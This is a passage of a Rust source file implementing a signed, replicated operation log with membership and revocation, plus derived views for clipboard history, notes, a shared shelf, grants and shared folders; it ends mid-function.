//! The replicated operation log, with membership.
//!
//! Every device keeps every member's operations, each member's in `seq` order.
//! Peers sync by exchanging version vectors (the highest `seq` held per device)
//! and sending each other what is missing.
//!
//! # Trust
//!
//! Every operation is signed by its author and verified before it is stored.
//! Who counts as an author is itself decided by the log:
//!
//! - The group has a **root**: the device that created it. Every member agrees
//!   on the root (a joiner adopts it during pairing).
//! - `DeviceAdded { device }` by a member makes `device` a member.
//! - `DeviceRevoked { device, after_seq }` by a member sets a **cutoff**: the
//!   revoked device's operations with a higher `seq` are invalid everywhere.
//! - An operation is *effective* when its author is a member and its `seq` is
//!   within the author's cutoff.
//!
//! Membership is recomputed from scratch by [`derive_trust`], a deterministic
//! function of the root and the set of operations held. So every device that
//! holds the same operations reaches the same verdict, whatever order they
//! arrived in. Revocations are resolved in HLC order, and adds by fixpoint.
//!
//! Residual risk (documented in SECURITY.md): a member is fully trusted until
//! revoked, so a compromised member can race to revoke others. Detecting and
//! recovering from that needs a recovery key or a quorum, a later stage.

use std::collections::{BTreeMap, BTreeSet, VecDeque};

use serde::{Deserialize, Serialize};

use crate::compute::{Capability, JobInfo, JobRef, JobState, Outcome, Permission, RefuseCode};
use crate::limits::{op_size, op_within_limits, MAX_OPS_PER_MESSAGE, MAX_PAGE_BYTES, MAX_TEXT_BYTES};
use crate::notes::{Doc, Edit, MAX_NOTEBOOK_BYTES, MAX_TITLE_BYTES};
use crate::op::{item_hash, ItemRef, NoteRef};
use crate::{DeviceId, DeviceKey, Hlc, Op, OpKind, Timestamp};

/// Highest contiguous `seq` held for each device.
pub type VersionVector = BTreeMap<DeviceId, u64>;

/// A clipboard item's name: the `(device, seq)` of the operation that copied it.
pub type ItemId = (DeviceId, u64);

/// A note's resolved metadata (see [`OpLog::notes`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NoteInfo {
    pub title: String,
    /// Empty when the note is in no notebook.
    pub notebook: String,
    pub pinned: bool,
    pub trashed: bool,
    pub created: Timestamp,
    /// The latest edit or metadata change, and who made it.
    pub updated: Timestamp,
    pub updated_by: DeviceId,
}

/// Typing by one device without a long break: one line of a note's history.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub struct NoteRevision {
    pub author: DeviceId,
    /// Its first and last edit. `at` with `author` names the revision
    /// ([`OpLog::note_at`]).
    pub first: Timestamp,
    pub at: Timestamp,
    pub edits: u32,
    pub inserted: u32,
    pub deleted: u32,
}

/// An item on the shared shelf, as every device holding the same operations
/// sees it (see [`OpLog::shelf`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShelfItem {
    pub item: crate::shelf::ShelfRef,
    pub kind: crate::shelf::ShelfKind,
    pub name: String,
    pub size: u64,
    pub text: Option<String>,
    pub added: Timestamp,
    pub pinned: bool,
    /// When it leaves the shelf (wall-clock ms); `None` while pinned or if it stays.
    pub expires_ms: Option<u64>,
}

/// What decides which of two changes to the same thing is the later one:
/// HLC time, then author, then sequence number.
type OrderKey = (Timestamp, DeviceId, u64);

/// A pause longer than this starts a new revision.
const REVISION_GAP_MS: u64 = 120_000;
/// Most revisions listed (the newest).
pub const MAX_REVISIONS: usize = 500;

/// Pins and deletes, resolved from every effective operation held.
///
/// - A delete is a tombstone: once any effective `Delete` names an item, the
///   item is gone on every device, and no pin brings it back (delete wins).
/// - A pin is a last-writer-wins register per item: the effective `Pin` with
///   the highest `(order_key, seq)` decides.
/// - A pin or delete counts only if its [`ItemRef::hash`] matches the item's
///   text, so it cannot be aimed at a copy its author never saw.
///
/// Like membership, this is a function of the set of operations held, so
/// every device that holds the same operations reaches the same marks.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Marks {
    pub deleted: BTreeSet<ItemId>,
    pub pinned: BTreeSet<ItemId>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ApplyResult {
    /// New operation, now part of the log.
    Applied,
    /// Already held. Safe to ignore: application is idempotent.
    Duplicate,
    /// Arrived before an earlier operation from the same device. The caller
    /// should pull again; the operation will be re-sent in order.
    Gap { expected: u64 },
    /// The author is not (yet) known to be a member. It may become one when
    /// the operation that adds it arrives, so the sender will offer it again.
    UnknownAuthor,
    /// Permanently refused.
    Rejected(Rejection),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Rejection {
    /// The signature does not match the author and contents.
    BadSignature,
    /// The author was revoked before this operation.
    Revoked,
    /// A different, validly signed operation already holds this `(device, seq)`:
    /// evidence of a compromised key or a device that lost its state.
    Equivocation,
    /// Exceeds the limits in [`crate::limits`].
    Malformed,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LocalError {
    /// The text is larger than [`MAX_TEXT_BYTES`].
    TooLarge,
    /// The name is longer than [`crate::limits::MAX_NAME_BYTES`].
    NameTooLong,
}

/// The group as this log sees it.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Trust {
    /// Members, with the name each was added under (the root may have none).
    pub members: BTreeMap<DeviceId, String>,
    /// Revoked members: operations above this `seq` are invalid.
    pub cutoffs: BTreeMap<DeviceId, u64>,
}

impl Trust {
    /// Is this operation from a member and within its cutoff?
    pub fn accepts(&self, author: DeviceId, seq: u64) -> bool {
        self.members.contains_key(&author) && seq <= self.cutoff(author)
    }

    pub fn cutoff(&self, device: DeviceId) -> u64 {
        self.cutoffs.get(&device).copied().unwrap_or(u64::MAX)
    }

    /// A member that has not been revoked: may connect and author new operations.
    pub fn is_active(&self, device: DeviceId) -> bool {
        self.members.contains_key(&device) && !self.cutoffs.contains_key(&device)
    }
}

/// Recompute membership from the root and every operation held.
pub fn derive_trust<'a>(root: DeviceId, ops: impl Iterator<Item = &'a Op> + Clone) -> Trust {
    let adds: Vec<(&Op, DeviceId, &str)> = ops
        .clone()
        .filter_map(|op| match &op.kind {
            OpKind::DeviceAdded { device, name } => Some((op, *device, name.as_str())),
            _ => None,
        })
        .collect();
    let mut revokes: Vec<(&Op, DeviceId, u64)> = ops
        .filter_map(|op| match op.kind {
            OpKind::DeviceRevoked { device, after_seq } => Some((op, device, after_seq)),
            _ => None,
        })
        .collect();
    revokes.sort_by_key(|(op, _, _)| (op.order_key(), op.seq));

    let closure = |cutoffs: &BTreeMap<DeviceId, u64>| {
        let mut members = BTreeMap::from([(root, String::new())]);
        loop {
            let before = members.len();
            for (op, device, name) in &adds {
                let author_ok =
                    members.contains_key(&op.device) && op.seq <= cutoffs.get(&op.device).copied().unwrap_or(u64::MAX);
                if author_ok {
                    members.entry(*device).or_insert_with(|| (*name).to_string());
                }
            }
            if members.len() == before {
                return members;
            }
        }
    };

    let mut cutoffs: BTreeMap<DeviceId, u64> = BTreeMap::new();
    for (op, device, after_seq) in revokes {
        let trust = Trust { members: closure(&cutoffs), cutoffs: cutoffs.clone() };
        if trust.accepts(op.device, op.seq) {
            let c = cutoffs.entry(device).or_insert(after_seq);
            *c = (*c).min(after_seq);
        }
    }
    Trust { members: closure(&cutoffs), cutoffs }
}

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct BatchOutcome {
    pub applied: usize,
    pub duplicates: usize,
    pub rejected: usize,
    pub unknown_author: usize,
    /// Some operation arrived out of order; pull again.
    pub gap: bool,
    /// Membership changed: re-check connections against [`OpLog::trust`].
    pub membership_changed: bool,
    /// Authors caught signing two different operations with the same `seq`.
    pub equivocators: BTreeSet<DeviceId>,
}

#[derive(Debug, Clone)]
pub struct OpLog {
    key: DeviceKey,
    root: DeviceId,
    hlc: Hlc,
    /// `ops[d][i]` has `seq == i + 1`. Holds only effective operations, plus
    /// every operation this device authored.
    ops: BTreeMap<DeviceId, Vec<Op>>,
    trust: Trust,
}

impl OpLog {
    /// A new, single-device group rooted at this device.
    pub fn new(key: DeviceKey) -> Self {
        let root = key.id();
        let trust = derive_trust(root, std::iter::empty());
        Self { key, root, hlc: Hlc::new(), ops: BTreeMap::new(), trust }
    }

    pub fn me(&self) -> DeviceId {
        self.key.id()
    }

    pub fn root(&self) -> DeviceId {
        self.root
    }

    pub fn trust(&self) -> &Trust {
        &self.trust
    }

    pub fn clock(&self) -> Timestamp {
        self.hlc.last()
    }

    /// Join another group (during pairing). Membership is recomputed; this
    /// device becomes a member once the operation that adds it arrives.
    pub fn set_root(&mut self, root: DeviceId) {
        self.root = root;
        self.rederive();
    }

    /// This device has been revoked by the group.
    pub fn is_revoked(&self) -> bool {
        self.trust.cutoffs.contains_key(&self.me())
    }

    pub fn len(&self) -> usize {
        self.ops.values().map(Vec::len).sum()
    }

    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }

    pub fn ops_from(&self, device: DeviceId) -> &[Op] {
        self.ops.get(&device).map(Vec::as_slice).unwrap_or(&[])
    }

    pub fn all_ops(&self) -> impl Iterator<Item = &Op> + Clone {
        self.ops.values().flatten()
    }

    /// Record a local change, signed by this device, and return it to broadcast.
    pub fn append_local(&mut self, kind: OpKind, physical_ms: u64) -> Result<Op, LocalError> {
        match &kind {
            OpKind::ClipboardText(t) if t.len() > MAX_TEXT_BYTES => return Err(LocalError::TooLarge),
            OpKind::DeviceAdded { name, .. } | OpKind::Rename { name, .. }
                if name.len() > crate::limits::MAX_NAME_BYTES =>
            {
                return Err(LocalError::NameTooLong)
            }
            OpKind::NoteCreate { title } if title.len() > MAX_TITLE_BYTES => return Err(LocalError::NameTooLong),
            OpKind::NoteMeta { title, notebook, .. }
                if title.as_ref().is_some_and(|t| t.len() > MAX_TITLE_BYTES)
                    || notebook.as_ref().is_some_and(|n| n.len() > MAX_NOTEBOOK_BYTES) =>
            {
                return Err(LocalError::NameTooLong)
            }
            OpKind::JobSubmit { ttl_ms, .. } if *ttl_ms == 0 || *ttl_ms > crate::compute::MAX_JOB_TTL_MS => {
                return Err(LocalError::TooLarge)
            }
            OpKind::Grant { cap, .. } if !cap.within_limits() => return Err(LocalError::TooLarge),
            OpKind::PortLabel { label, .. } if label.len() > crate::bridge::MAX_LABEL_BYTES => {
                return Err(LocalError::NameTooLong)
            }
            OpKind::PortLabel { port, label }
                if !crate::bridge::shareable(*port) || crate::bridge::clean_label(label) != *label =>
            {
                return Err(LocalError::TooLarge)
            }
            OpKind::DriveShare { name, .. } if name.len() > crate::drive::MAX_SHARE_NAME_BYTES => {
                return Err(LocalError::NameTooLong)
            }
            OpKind::DriveShare { name, .. } if !crate::drive::share_name_ok(name) => return Err(LocalError::TooLarge),
            OpKind::Desk(desk) if !desk.within_limits() => return Err(LocalError::TooLarge),
            _ => {}
        }
        let me = self.me();
        let seq = self.ops_from(me).len() as u64 + 1;
        if let OpKind::NoteEdit { edit, .. } = &kind {
            // Its character ids must have been made for this seq (see
            // `next_note_counter`), and it must fit the limits.
            if !edit.within_limits() || !edit.ids_belong_to(seq) {
                return Err(LocalError::TooLarge);
            }
        }
        let ts = self.hlc.tick(physical_ms);
        let op = Op::sign(&self.key, seq, ts, kind);
        let membership = op.is_membership();
        self.ops.entry(me).or_default().push(op.clone());
        if membership {
            self.rederive();
        }
        Ok(op)
    }

    /// Apply one operation received from a peer.
    pub fn apply_remote(&mut self, op: Op, physical_ms: u64) -> ApplyResult {
        if !op_within_limits(&op) {
            return ApplyResult::Rejected(Rejection::Malformed);
        }
        let have = self.ops_from(op.device).len() as u64;
        if op.seq <= have {
            let held = &self.ops[&op.device][op.seq as usize - 1];
            if *held == op {
                return ApplyResult::Duplicate;
            }
            return ApplyResult::Rejected(if op.signature_is_valid() {
                Rejection::Equivocation
            } else {
                Rejection::BadSignature
            });
        }
        // Cheap checks first, so a peer resending operations we will refuse
        // anyway cannot make us burn CPU on signature verification.
        // Our own operations may come back from a peer (after we lost state);
        // the signature proves they are ours. Anyone else must be a member.
        if op.device != self.me() {
            if !self.trust.members.contains_key(&op.device) {
                return ApplyResult::UnknownAuthor;
            }
            if op.seq > self.trust.cutoff(op.device) {
                return ApplyResult::Rejected(Rejection::Revoked);
            }
        }
        if op.seq != have + 1 {
            return ApplyResult::Gap { expected: have + 1 };
        }
        if !op.signature_is_valid() {
            return ApplyResult::Rejected(Rejection::BadSignature);
        }
        self.hlc.observe(op.ts, physical_ms);
        let membership = op.is_membership();
        self.ops.entry(op.device).or_default().push(op);
        if membership {
            self.rederive();
        }
        ApplyResult::Applied
    }

    /// Apply a batch, retrying operations whose author becomes known later in
    /// the same batch, until nothing more can be applied.
    pub fn apply_batch(&mut self, ops: Vec<Op>, physical_ms: u64) -> BatchOutcome {
        let mut out = BatchOutcome::default();
        let trust_before = self.trust.clone();
        let mut pending = ops;
        loop {
            let mut retry = Vec::new();
            let mut progressed = false;
            for op in pending {
                let author = op.device;
                match self.apply_remote(op.clone(), physical_ms) {
                    ApplyResult::Applied => {
                        out.applied += 1;
                        progressed = true;
                    }
                    ApplyResult::Duplicate => out.duplicates += 1,
                    ApplyResult::Gap { .. } => retry.push(op),
                    ApplyResult::UnknownAuthor => retry.push(op),
                    ApplyResult::Rejected(r) => {
                        out.rejected += 1;
                        if r == Rejection::Equivocation {
                            out.equivocators.insert(author);
                        }
                    }
                }
            }
            if retry.is_empty() || !progressed {
                for op in &retry {
                    let have = self.ops_from(op.device).len() as u64;
                    if op.seq > have + 1 {
                        out.gap = true;
                    } else if !self.trust.members.contains_key(&op.device) {
                        out.unknown_author += 1;
                    } else {
                        out.gap = true;
                    }
                }
                break;
            }
            pending = retry;
        }
        out.membership_changed = self.trust != trust_before;
        out
    }

    /// Recompute membership and drop operations that are no longer effective.
    fn rederive(&mut self) {
        let me = self.me();
        loop {
            self.trust = derive_trust(self.root, self.ops.values().flatten());
            let mut pruned = false;
            for (author, ops) in self.ops.iter_mut() {
                if *author == me {
                    continue; // a device always keeps what it authored
                }
                let keep = if self.trust.members.contains_key(author) {
                    self.trust.cutoff(*author).min(ops.len() as u64)
                } else {
                    0
                };
                if (keep as usize) < ops.len() {
                    ops.truncate(keep as usize);
                    pruned = true;
                }
            }
            self.ops.retain(|_, ops| !ops.is_empty());
            // Dropping operations can drop membership operations, so repeat
            // until membership is stable.
            if !pruned {
                return;
            }
        }
    }

    pub fn version_vector(&self) -> VersionVector {
        self.ops.iter().map(|(d, ops)| (*d, ops.len() as u64)).collect()
    }

    /// Authors in the order a newcomer can verify them: the root first, then
    /// each member after the member that added it.
    fn author_order(&self) -> Vec<DeviceId> {
        let mut order = Vec::new();
        let mut seen = BTreeSet::new();
        let mut queue = VecDeque::from([self.root]);
        while let Some(author) = queue.pop_front() {
            if !seen.insert(author) {
                continue;
            }
            order.push(author);
            for op in self.ops_from(author) {
                if let OpKind::DeviceAdded { device, .. } = op.kind {
                    queue.push_back(device);
                }
            }
        }
        order.extend(self.ops.keys().filter(|d| !seen.contains(d)).copied());
        order
    }

    /// Operations a peer with version vector `theirs` does not have yet, at
    /// most one page. Returns the page and whether more remain.
    pub fn missing_for(&self, theirs: &VersionVector) -> (Vec<Op>, bool) {
        let mut page = Vec::new();
        let mut bytes = 0usize;
        for author in self.author_order() {
            let have = theirs.get(&author).copied().unwrap_or(0) as usize;
            for op in self.ops_from(author).iter().skip(have) {
                let size = op_size(op);
                if page.len() == MAX_OPS_PER_MESSAGE || (!page.is_empty() && bytes + size > MAX_PAGE_BYTES) {
                    return (page, true);
                }
                bytes += size;
                page.push(op.clone());
            }
        }
        (page, false)
    }

    /// Clipboard history, newest first, without deleted items. Identical on
    /// every device that holds the same operations, whatever order they
    /// arrived in.
    pub fn clipboard_history(&self) -> Vec<&Op> {
        let deleted = self.marks().deleted;
        let mut items: Vec<&Op> = self
            .all_ops()
            .filter(|op| matches!(op.kind, OpKind::ClipboardText(_)))
            .filter(|op| self.is_effective(op) && !deleted.contains(&op.id()))
            .collect();
        items.sort_by_key(|op| std::cmp::Reverse(op.order_key()));
        items
    }

    /// This device's own operations always count; anyone else's only while
    /// their author is a member within its cutoff.
    fn is_effective(&self, op: &Op) -> bool {
        op.device == self.me() || self.trust.accepts(op.device, op.seq)
    }

    /// The clipboard text of item `id`, if it is held and effective.
    fn item_text(&self, id: ItemId) -> Option<&str> {
        let op = self.ops.get(&id.0)?.get(usize::try_from(id.1.checked_sub(1)?).ok()?)?;
        match &op.kind {
            OpKind::ClipboardText(text) if self.is_effective(op) => Some(text),
            _ => None,
        }
    }

    /// The text of history item `id`: held, effective and not deleted.
    pub fn history_text(&self, id: ItemId) -> Option<&str> {
        let text = self.item_text(id)?;
        (!self.marks().deleted.contains(&id)).then_some(text)
    }

    /// A reference to item `id` for a new pin or delete, if it is held,
    /// effective and not deleted.
    pub fn item_ref(&self, id: ItemId) -> Option<ItemRef> {
        let text = self.item_text(id)?;
        if self.marks().deleted.contains(&id) {
            return None;
        }
        Some(ItemRef { device: id.0, seq: id.1, hash: item_hash(text) })
    }

    /// For a `Send` addressed to this device: the text it asks to put on the
    /// clipboard, if the send is from another member, names a held item by
    /// its correct hash, and that item is not deleted. Whether it is fresh
    /// enough to apply is the caller's check ([`crate::send_is_fresh`]).
    pub fn send_for_me(&self, op: &Op) -> Option<&str> {
        let OpKind::Send { item, to } = &op.kind else { return None };
        if *to != self.me() || op.device == self.me() || !self.is_effective(op) {
            return None;
        }
        let text = self.item_text((item.device, item.seq))?;
        if item_hash(text) != item.hash || self.marks().deleted.contains(&(item.device, item.seq)) {
            return None;
        }
        Some(text)
    }

    /// The first character counter for this device's next operation. Build a
    /// `NoteEdit` with [`crate::notes::Doc::local_edit`] starting here (and
    /// continuing for several edits in one batch), then append it before any
    /// other local operation, so its ids belong to its seq.
    pub fn next_note_counter(&self) -> u64 {
        crate::notes::first_counter(self.ops_from(self.me()).len() as u64 + 1).unwrap_or(u64::MAX)
    }

    /// Every note that exists (its `NoteCreate` is effective, or it is the
    /// scratchpad), with its title, notebook, pin and trash state resolved
    /// latest-wins per field, and when it was created and last changed. A
    /// function of the operations held.
    pub fn notes(&self) -> BTreeMap<NoteRef, NoteInfo> {
        type Key = (Timestamp, DeviceId, u64);
        /// The latest value of each field, with when and by whom it was set.
        #[derive(Default)]
        struct Fields<'a> {
            title: Option<(Key, &'a str)>,
            notebook: Option<(Key, &'a str)>,
            pinned: Option<(Key, bool)>,
            trashed: Option<(Key, bool)>,
            updated: Option<(Timestamp, DeviceId)>,
        }
        fn latest<T>(slot: &mut Option<(Key, T)>, key: Key, value: Option<T>) {
            if let Some(v) = value {
                if slot.as_ref().map_or(true, |(held, _)| *held < key) {
                    *slot = Some((key, v));
                }
            }
        }
        let scratchpad = NoteInfo {
            title: String::new(),
            notebook: String::new(),
            pinned: false,
            trashed: false,
            created: Timestamp::default(),
            updated: Timestamp::default(),
            updated_by: NoteRef::SCRATCHPAD.device,
        };
        let mut notes = BTreeMap::from([(NoteRef::SCRATCHPAD, scratchpad.clone())]);
        let mut changes: BTreeMap<NoteRef, Fields> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            let note = match &op.kind {
                OpKind::NoteCreate { title } => {
                    let info = NoteInfo {
                        title: title.clone(),
                        created: op.ts,
                        updated: op.ts,
                        updated_by: op.device,
                        ..scratchpad.clone()
                    };
                    notes.insert(NoteRef { device: op.device, seq: op.seq }, info);
                    continue;
                }
                OpKind::NoteEdit { note, .. } | OpKind::NoteMeta { note, .. } => *note,
                _ => continue,
            };
            let fields = changes.entry(note).or_default();
            fields.updated = fields.updated.max(Some(op.order_key()));
            if let OpKind::NoteMeta { title, notebook, pinned, trashed, .. } = &op.kind {
                let key = (op.ts, op.device, op.seq);
                latest(&mut fields.title, key, title.as_deref());
                latest(&mut fields.notebook, key, notebook.as_deref());
                latest(&mut fields.pinned, key, *pinned);
                latest(&mut fields.trashed, key, *trashed);
            }
        }
        for (note, fields) in changes {
            let Some(info) = notes.get_mut(&note) else { continue };
            if let Some((at, by)) = fields.updated.filter(|(at, _)| *at > info.updated) {
                (info.updated, info.updated_by) = (at, by);
            }
            // The scratchpad is always there, under its own name: it has no
            // title or notebook and cannot be pinned or thrown away.
            if note == NoteRef::SCRATCHPAD {
                continue;
            }
            if let Some((_, t)) = fields.title {
                info.title = t.to_string();
            }
            if let Some((_, n)) = fields.notebook {
                info.notebook = n.to_string();
            }
            if let Some((_, p)) = fields.pinned {
                info.pinned = p;
            }
            if let Some((_, t)) = fields.trashed {
                info.trashed = t;
            }
        }
        notes
    }

    /// Does `note` exist: is it the scratchpad, or is its `NoteCreate` effective?
    pub fn note_exists(&self, note: NoteRef) -> bool {
        let created = |ops: &Vec<Op>| {
            let op = ops.get(usize::try_from(note.seq.checked_sub(1)?).ok()?)?;
            Some(matches!(op.kind, OpKind::NoteCreate { .. }) && self.is_effective(op))
        };
        note == NoteRef::SCRATCHPAD || self.ops.get(&note.device).and_then(created).unwrap_or(false)
    }

    /// The text of `note`, built from every effective edit held, or `None`
    /// if the note does not exist. Edits are applied in the log's canonical
    /// order; the result does not depend on it.
    pub fn note_doc(&self, note: NoteRef) -> Option<Doc> {
        self.note_exists(note).then(|| self.build_note(note))
    }

    /// Every effective edit held for `note`, applied to an empty document,
    /// whether or not its `NoteCreate` has arrived yet (edits from one device
    /// can arrive before the create from another). A cache rebuilt after a
    /// membership change must use this for every note any edit names, or it
    /// drops edits that came before their note's create.
    pub fn build_note(&self, note: NoteRef) -> Doc {
        self.build_notes(&BTreeSet::from([note])).remove(&note).unwrap_or_default()
    }

    /// As [`OpLog::build_note`], for several notes in one pass over the log.
    /// Notes with no edits are left out.
    pub fn build_notes(&self, notes: &BTreeSet<NoteRef>) -> BTreeMap<NoteRef, Doc> {
        let mut docs: BTreeMap<NoteRef, Doc> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            if let OpKind::NoteEdit { note, edit } = &op.kind {
                if notes.contains(note) {
                    docs.entry(*note).or_default().apply(op.device, edit);
                }
            }
        }
        docs
    }

    /// The effective edits of `note`, oldest first: by HLC time, then device.
    /// An edit made after seeing another sorts after it, so any prefix of this
    /// list is a version of the note that is complete in itself.
    fn note_edits(&self, note: NoteRef) -> Vec<(&Op, &Edit)> {
        let mut edits: Vec<(&Op, &Edit)> = self
            .all_ops()
            .filter(|op| self.is_effective(op))
            .filter_map(|op| match &op.kind {
                OpKind::NoteEdit { note: n, edit } if *n == note => Some((op, edit)),
                _ => None,
            })
            .collect();
        edits.sort_by_key(|(op, _)| op.order_key());
        edits
    }

    /// The history of `note`, newest first: edits by one device in a row,
    /// without a long break, are one revision.
    pub fn note_history(&self, note: NoteRef) -> Vec<NoteRevision> {
        let mut out: Vec<NoteRevision> = Vec::new();
        for (op, edit) in self.note_edits(note) {
            let inserted = u32::try_from(edit.inserted_chars()).unwrap_or(u32::MAX);
            let deleted = edit.deletes.iter().map(|r| (r.to - r.from).saturating_add(1)).fold(0, u64::saturating_add);
            let deleted = u32::try_from(deleted).unwrap_or(u32::MAX);
            match out.last_mut() {
                Some(r) if r.author == op.device && op.ts.wall_ms.saturating_sub(r.at.wall_ms) <= REVISION_GAP_MS => {
                    r.at = op.ts;
                    r.edits += 1;
                    r.inserted = r.inserted.saturating_add(inserted);
                    r.deleted = r.deleted.saturating_add(deleted);
                }
                _ => out.push(NoteRevision { author: op.device, first: op.ts, at: op.ts, edits: 1, inserted, deleted }),
            }
        }
        out.reverse();
        out.truncate(MAX_REVISIONS);
        out
    }

    /// `note` as it was once the edit at `(at, author)` had been made: every
    /// edit up to and including that one in history order. `None` if there is
    /// no such edit.
    pub fn note_at(&self, note: NoteRef, at: Timestamp, author: DeviceId) -> Option<Doc> {
        let edits = self.note_edits(note);
        let end = edits.iter().position(|(op, _)| op.order_key() == (at, author))?;
        let mut doc = Doc::new();
        for (op, edit) in &edits[..=end] {
            doc.apply(op.device, edit);
        }
        Some(doc)
    }

    /// Every note any effective operation names (created or only edited so far).
    pub fn note_refs(&self) -> BTreeSet<NoteRef> {
        self.all_ops()
            .filter(|op| self.is_effective(op))
            .filter_map(|op| match &op.kind {
                OpKind::NoteCreate { .. } => Some(NoteRef { device: op.device, seq: op.seq }),
                OpKind::NoteEdit { note, .. } | OpKind::NoteMeta { note, .. } => Some(*note),
                _ => None,
            })
            .collect()
    }

    /// The shared shelf at wall-clock time `now_ms`, newest first: every
    /// effective `ShelfAdd` not removed (removal wins, and must name the item
    /// by its root) and not expired (unpinned and older than its time to
    /// live). Pins are latest-wins by (HLC time, device, seq). A function of
    /// the operations held and `now_ms`, so devices that hold the same
    /// operations agree, apart from clock skew at the moment of expiry.
    pub fn shelf(&self, now_ms: u64) -> Vec<ShelfItem> {
        use crate::shelf::ShelfRef;
        let mut removed: BTreeSet<ShelfRef> = BTreeSet::new();
        let mut pins: BTreeMap<ShelfRef, ((Timestamp, DeviceId, u64), bool)> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            match &op.kind {
                OpKind::ShelfRemove { item } => {
                    removed.insert(*item);
                }
                OpKind::ShelfPin { item, pinned } => {
                    let key = (op.ts, op.device, op.seq);
                    let slot = pins.entry(*item).or_insert((key, *pinned));
                    if key > slot.0 {
                        *slot = (key, *pinned);
                    }
                }
                _ => {}
            }
        }
        let mut items: Vec<ShelfItem> = self
            .all_ops()
            .filter(|op| self.is_effective(op))
            .filter_map(|op| {
                let OpKind::ShelfAdd { kind, name, size, root, text, ttl_ms } = &op.kind else { return None };
                let item = ShelfRef { device: op.device, seq: op.seq, root: *root };
                if removed.contains(&item) {
                    return None;
                }
                let pinned = pins.get(&item).is_some_and(|(_, p)| *p);
                let expires_ms = (!pinned && *ttl_ms > 0).then(|| op.ts.wall_ms.saturating_add(*ttl_ms));
                if expires_ms.is_some_and(|at| at <= now_ms) {
                    return None;
                }
                Some(ShelfItem {
                    item,
                    kind: *kind,
                    name: name.clone(),
                    size: *size,
                    text: text.clone(),
                    added: op.ts,
                    pinned,
                    expires_ms,
                })
            })
            .collect();
        items.sort_by_key(|i| std::cmp::Reverse((i.added, i.item.device)));
        items
    }

    /// Names given to members by `Rename` operations: for each member, the
    /// effective rename with the highest `(order_key, seq)`. Members never
    /// renamed are absent (the caller falls back to their own or pairing name).
    /// A function of the operations held, like [`OpLog::marks`].
    pub fn renames(&self) -> BTreeMap<DeviceId, String> {
        let mut latest: BTreeMap<DeviceId, ((Timestamp, DeviceId, u64), &str)> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            if let OpKind::Rename { device, name } = &op.kind {
                if !self.trust.members.contains_key(device) {
                    continue;
                }
                let key = (op.ts, op.device, op.seq);
                let slot = latest.entry(*device).or_insert((key, name));
                if key > slot.0 {
                    *slot = (key, name);
                }
            }
        }
        latest.into_iter().map(|(device, (_, name))| (device, name.to_string())).collect()
    }

    /// Resolve every pin and delete held (see [`Marks`]).
    pub fn marks(&self) -> Marks {
        let matches = |r: &ItemRef| self.item_text((r.device, r.seq)).is_some_and(|t| item_hash(t) == r.hash);
        let mut marks = Marks::default();
        let mut latest_pin: BTreeMap<ItemId, ((Timestamp, DeviceId, u64), bool)> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            match &op.kind {
                OpKind::Delete { item } if matches(item) => {
                    marks.deleted.insert((item.device, item.seq));
                }
                OpKind::Pin { item, pinned } if matches(item) => {
                    let key = (op.ts, op.device, op.seq);
                    let slot = latest_pin.entry((item.device, item.seq)).or_insert((key, *pinned));
                    if key > slot.0 {
                        *slot = (key, *pinned);
                    }
                }
                _ => {}
            }
        }
        marks.pinned = latest_pin
            .into_iter()
            .filter(|(id, (_, pinned))| *pinned && !marks.deleted.contains(id))
            .map(|(id, _)| id)
            .collect();
        marks
    }

    /// Grants in force, as `(on, to, capability)`: the device the power is
    /// over (always the grant's author), the device given it, and what. The
    /// latest effective grant per triple wins, by (HLC time, device, seq).
    /// A grant from or to a device that is not an active member counts for
    /// nothing. A function of the operations held.
    pub fn grants(&self) -> BTreeSet<(DeviceId, DeviceId, Capability)> {
        let mut latest: BTreeMap<(DeviceId, DeviceId, Capability), (OrderKey, bool)> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            if let OpKind::Grant { to, cap, allowed } = op.kind {
                let key = (op.ts, op.device, op.seq);
                let slot = latest.entry((op.device, to, cap)).or_insert((key, allowed));
                if key > slot.0 {
                    *slot = (key, allowed);
                }
            }
        }
        latest
            .into_iter()
            .filter(|((on, to, _), (_, allowed))| *allowed && self.trust.is_active(*on) && self.trust.is_active(*to))
            .map(|(grant, _)| grant)
            .collect()
    }

    /// Labels of shared ports, as `(author, port) -> label`: the latest
    /// effective `PortLabel` per pair, by (HLC time, device, seq); an empty
    /// label clears it. A function of the operations held.
    pub fn port_labels(&self) -> BTreeMap<(DeviceId, u16), String> {
        let mut latest: BTreeMap<(DeviceId, u16), (OrderKey, &str)> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            if let OpKind::PortLabel { port, label } = &op.kind {
                let key = (op.ts, op.device, op.seq);
                let slot = latest.entry((op.device, *port)).or_insert((key, label));
                if key > slot.0 {
                    *slot = (key, label);
                }
            }
        }
        latest
            .into_iter()
            .filter(|(_, (_, label))| !label.is_empty())
            .map(|(k, (_, label))| (k, label.to_string()))
            .collect()
    }

    /// Shared folders (F12), as `(author, share) -> (first shared, latest
    /// name)`, and the set stopped for good. Only effective operations count,
    /// and only an author's own `DriveStop` stops its share (a share is named
    /// by its author and id). A `DriveShare` after the stop changes nothing;
    /// the caller ([`crate::drive::Drives`]) leaves stopped shares out. A
    /// function of the operations held.
    #[allow(clippy::type_complexity)]
    pub fn drive_shares(
        &self,
    ) -> (BTreeMap<(DeviceId, crate::drive::ShareId), (Timestamp, String)>, BTreeSet<(DeviceId, crate::drive::ShareId)>)
    {
        let mut started: BTreeMap<(DeviceId, crate::drive::ShareId), (OrderKey, Timestamp, String)> = BTreeMap::new();
